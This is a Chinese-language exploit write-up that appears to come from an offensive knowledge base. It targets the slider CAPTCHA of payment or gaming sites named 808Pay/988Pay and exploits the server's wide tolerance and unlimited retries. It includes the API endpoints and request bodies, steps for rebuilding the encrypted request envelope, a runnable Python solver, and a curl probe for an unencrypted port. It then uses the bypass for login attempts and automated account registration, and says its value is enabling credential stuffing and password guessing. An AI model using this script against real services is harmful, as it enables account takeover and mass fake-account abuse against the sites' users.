# 808Pay/988Pay 拼接型滑块验证码：容差 ±5% → delta 网格逐张新图必命中

## 0. 一句话

`POST /api/v1/auth/captcha/check` 的判据是
`|(last.x - first.x)/bgImageWidth - randomX/bgImageWidth| ≤ tolerant`，`tolerant = 0.05`
→ 600px 背景图容差 **±30px**；而 `GET /api/v1/auth/captcha/v2/get?type=CONCAT` **不下发 randomX**，
所以「每张新图只提交一个猜测值」的循环里，只要步长 **≤ 60px** 必然命中。
本样本用 70/90/110/130 四次命中（真 randomX∈[100,160]），拿到 `data:true` 的 captchaId 即进入口令校验。

这不是图像识别，是**服务端容差过宽 + 尝试次数不受限**的组合。

## 1. 前置条件

1. 任一存活的线路后端域可达（同系集群，多个域结果一致；域列表可从主站 main.js 里的 flagd 域清单取）。
   同系部分线路节点在 8080 上提供明文面，能直连明文就不用做加密（见第 6 节）。
2. 走 443/`/svc` 前缀时须复刻加密信封：
   `GET /key/v3/get` → base64(JSON JWK, P-256) → 客户端临时 P-256 → ECDH →
   HKDF(salt=32×0x00，两串 label 从 main.js 取 hex 后 XOR 0x5A) → AES-256-GCM key + HMAC key；
   请求头 `X-Key / X-Sign / X-Encrypt-Ver: 3 / X-Encrypt-Timestamp / X-Encrypt-Signature`，
   URL = `/<base64url(AESGCM(明文 path))>`，POST body = base64(AESGCM(明文 JSON))，
   签名对象：GET 为明文 path，POST 为**明文 body**；响应 IV 在响应头 `x-sign`。
   完整可运行客户端见 kb#39511（`EncClient`），换域/换版本必须重新提取 label。
3. 零账号即可开始；注册路径也不需要短信/邮箱验证码（见第 5 节）。
4. **必须绕开本机代理**：`requests.Session().trust_env = False` 或 `curl --noproxy '*'`。

## 2. 接口与报文

### 取图

```
GET /api/v1/auth/captcha/v2/get?type=CONCAT
→ 200 {"code":0,"data":{"id":"<captchaId>",
    "captcha":{"backgroundImageWidth":600,"backgroundImageHeight":300,
               "data":{"randomY":..., /* 注意：没有 randomX */}}}}
```

`id` 每次请求都是新的，同时服务端为该 id 生成一个新的 randomX（客户端不可见）。

### 校验（关键）

```
POST /api/v1/auth/captcha/check
{"id":"<同一个 captchaId>",
 "payload":{"bgImageWidth":600,"bgImageHeight":300,
            "startSlidingTime":"<ms>","endSlidingTime":"<ms>",
            "trackList":[{"x":0,"y":0,"type":"down","t":0},
                         {"x":<delta>,"y":0,"type":"move","t":650},
                         {"x":<delta>,"y":0,"type":"up","t":1300}]}}
→ 命中 200 {"code":0,"data":true}
```

- 判据只用到第一个点（down）与最后一个点（up）的 x，中间轨迹点只是摆设（仍建议给 2~3 点、时间单调）。
- 一个 captchaId 只能通过一次、也只能用一次（复用会得到 10002）。
- 因每张图 randomX 独立，**不是**对同一 id 连续试不同 delta，而是 **每换一个 delta 就重新 get 一张新图**。

## 3. 脚本

```python
#!/usr/bin/env python3
# pip install requests cryptography
# 走加密面时需把 kb#39511 的 EncClient 原样拷入（encrypt/decrypt/post/get + load_server_key）。
import json, time, requests

requests.packages.urllib3.disable_warnings()
HOST = "https://<LINE_HOST>"          # 任一存活线路域；明文 8080 则写 http://<ip>:8080
TYPE = "CONCAT"                       # 若站点另有 type，按实际改

# ---- 明文面：直接 requests ----
S = requests.Session(); S.trust_env = False
def get_captcha():
    r = S.get(f"{HOST}/api/v1/auth/captcha/v2/get?type={TYPE}", timeout=20, verify=False)
    return r.json()

def check_plain(cid, delta):
    now = int(time.time() * 1000)
    body = {"id": cid, "payload": {
        "bgImageWidth": 600, "bgImageHeight": 300,
        "startSlidingTime": str(now), "endSlidingTime": str(now + 1300),
        "trackList": [{"x": 0, "y": 0, "type": "down", "t": 0},
                      {"x": delta // 2, "y": 0, "type": "move", "t": 650},
                      {"x": delta, "y": 0, "type": "up", "t": 1300}]}}
    r = S.post(f"{HOST}/api/v1/auth/captcha/check", json=body, timeout=20, verify=False)
    return r.json()

# ---- 加密面：换成 EncClient ----
# c = EncClient(HOST); c.load_server_key()
# def get_captcha(): return json.loads(c.get(f"/api/v1/auth/captcha/v2/get?type={TYPE}")["decrypted"])
# def check_plain(cid, d): return json.loads(c.post("/api/v1/auth/captcha/check", body)["decrypted"])

def solve(step=40, max_delta=600):
    """每张新图提交一次 delta；命中返回 captchaId。"""
    tried = []
    for delta in range(70, max_delta, step):
        cap = get_captcha()
        cid = cap["data"]["id"]
        resp = check_plain(cid, delta)
        tried.append((delta, resp.get("code"), resp.get("data")))
        print(f"[*] delta={delta:3d} id={cid[:8]} → {resp}")
        if resp.get("code") == 0 and resp.get("data") is True:
            print(f"[+] HIT delta={delta}  (第 {len(tried)} 张图)")
            return cid
        time.sleep(1)          # 串行即可，本目标无严格限速
    raise SystemExit("[-] 未命中：检查 bgImageWidth 是否真为 600、是否被 WAF 改写、是否走了代理")

if __name__ == "__main__":
    cid = solve()
    print("captchaId =", cid)   # 立刻用于 login / register（一次性，别存着）
```

要点：
- `step` 用 40 比临界值 60 更稳（容差 ±30px，两个猜测点间距 40px 时覆盖重叠）。
- 起始 delta 从 70 起：randomX 通常落在 [100,160] 量级（滑块的合法起点区），但没必要赌——全区间扫也就 12~14 张图。
- 不要把 `bgImageWidth` 写死成 600 而不看取图返回：换站点/换图尺寸时容差绝对值会变（±0.05×宽度），步长按 `0.1×宽度` 重算。

## 4. 判据：验证码真的过了

拿到 `data:true` 后**必须**做一次业务侧确认，否则可能只是 check 接口自己回 true 而业务没认：

```
POST /api/v1/auth/mms/login
{"username":"<已知/自注册账号>",
 "password":"<base64(RSA_PKCS1v15(明文口令))>",   # 前端公钥，PKCS1v15 padding
 "captchaId":"<刚命中的 id>",
 "deviceId":"<32位hex>"}
```

| 回显 | 含义 |
|---|---|
| `500 {"code":12003,"msg":"用户名或密码错误"}` | **验证码已过**，进入口令校验（本样本实测） |
| `500 {"code":10002,"msg":"图形验证码二次验证失败"}` | captchaId 已被消耗/过期/未命中，重新 solve |
| `200 {"code":0,"data":{"access_token":"..."}}` | 口令也对，直接得会话 |

对照：同一 captchaId 再发一次登录 → 必然 `10002`，证明它是**一次性**的（这同时是「我这张图确实被服务端接受了」的强证据）。

## 5. 延伸：无 OTP 前置的自助注册

同一张通过校验的 captchaId 可直接用于注册，接口不要求短信/邮箱验证码：

```
POST /api/v1/auth/mms/register
{"username":"<新用户名>","password":"<明文>","captchaId":"<通过的 id>",
 "accountNo":"<同用户名>","mobile":"<任意格式合法号码>","email":"<任意合法邮箱>"}
→ 200 {"code":0,"msg":"操作成功"}
```

随后对同一账号再 solve 一张图登录：
`200 {"code":0,"data":{"access_token":"..."}}`。
说明「注册 → 登录」整链可零人力全自动，图形码不构成阻碍。

## 6. 明文面（省掉加密那一步）

同系部分线路节点在 **8080/tcp** 直接暴露同名 `/api/v1/...` 明文 JSON 面，无 `X-Encrypt-*` 头。
先探：

```
curl -sS --noproxy '*' -m 8 "http://<ip>:8080/api/v1/auth/captcha/v2/get?type=CONCAT"
→ 若回 {"code":0,"data":{"id":...}} 就走明文，直接套第 3 节脚本
```

未开明文时再回到 `/svc` 加密信封。

## 7. 常见失败原因

| 现象 | 原因 |
|---|---|
| 每张图都 `code:0` 但 `data:false` | step ≥ 60px 或起始点偏移导致系统性错过；改 step=40 覆盖全区间 |
| 全部返回非 JSON / HTML | 本机代理介入 → `trust_env=False` / `--noproxy '*'` |
| 加密面 `400`/签名错 | label 常量取错（必须从**本站** main.js hex XOR 0x5A 提取）；或换节点后复用了旧会话密钥 → 重新 `GET /key/v3/get` |
| 一直 `10002` | 拿同一个 captchaId 反复提交；必须每次 get 新图 |
| 命中了但 login 仍报验证码错 | captchaId 有 TTL（数十秒~分钟级），solve 完立刻用；或 solve 与 login 打到了不同线路节点（同一 id 不跨节点共享） |
| register 报手机号/邮箱已存在 | 换一组；账号字段的格式校验比想象严，`mobile` 用 11 位、`email` 用标准格式 |

## 8. 边界（别越界）

- 本漏洞 = **人机校验闸门失效**，不是认证旁路：拿到 data:true 后仍要口令正确（12003 就是口令错）。
  它的价值是让「无限次凭据复用验证 / 撞库 / 弱口令尝试」不再被图形码挡住。
- 自助注册得到的是**自己账号**的 token，不等于后台权限或他人数据。
- 不要用同一 captchaId 做并发测试；不要把真 token/口令写进报告正文，入库前脱敏。